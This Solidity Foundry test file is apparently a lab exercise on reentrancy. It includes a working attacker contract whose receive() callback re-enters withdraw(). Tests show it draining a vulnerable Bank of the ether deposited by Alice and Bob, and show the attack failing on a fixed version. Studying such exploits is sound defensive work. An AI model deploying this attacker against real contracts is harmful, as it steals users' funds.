// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test} from "forge-std/Test.sol";
import {Bank} from "./Bank.sol";
import {BankFixed} from "./BankFixed.sol";

interface IBank {
    function deposit() external payable;
    function withdraw() external;
}

contract BankAttacker {
    IBank public immutable bank;
    uint256 private depositAmount;

    constructor(IBank _bank) {
        bank = _bank;
    }

    function attack() external payable {
        depositAmount = msg.value;
        bank.deposit{value: depositAmount}();
        bank.withdraw();
    }

    receive() external payable {
        if (address(bank).balance >= depositAmount) {
            // Keep the initial withdrawal even if a repeated call is rejected.
            try bank.withdraw() {} catch {}
        }
    }
}

contract Lab1ReentrancyTest is Test {
    Bank bank;
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");

    function setUp() public {
        bank = new Bank();
        // Alice va Bob moi nguoi gui 5 ether, bank dang giu 10 ether
        vm.deal(alice, 5 ether);
        vm.deal(bob, 5 ether);
        vm.prank(alice);
        bank.deposit{value: 5 ether}();
        vm.prank(bob);
        bank.deposit{value: 5 ether}();
    }

    function test_AttackWorksOnVulnerable() public {
        BankAttacker attacker = new BankAttacker(IBank(address(bank)));
        attacker.attack{value: 1 ether}();

        assertEq(address(attacker).balance, 11 ether);
        assertEq(address(bank).balance, 0);
    }

    function test_AttackFailsOnFixed() public {
        BankFixed fixedBank = new BankFixed();
        vm.deal(alice, 5 ether);
        vm.deal(bob, 5 ether);
        vm.prank(alice);
        fixedBank.deposit{value: 5 ether}();
        vm.prank(bob);
        fixedBank.deposit{value: 5 ether}();

        BankAttacker attacker = new BankAttacker(IBank(address(fixedBank)));
        attacker.attack{value: 1 ether}();

        assertEq(address(attacker).balance, 1 ether);
        assertEq(fixedBank.balances(address(attacker)), 0);
        assertEq(address(fixedBank).balance, 10 ether);
        assertEq(fixedBank.balances(alice), 5 ether);
        assertEq(fixedBank.balances(bob), 5 ether);
    }
}
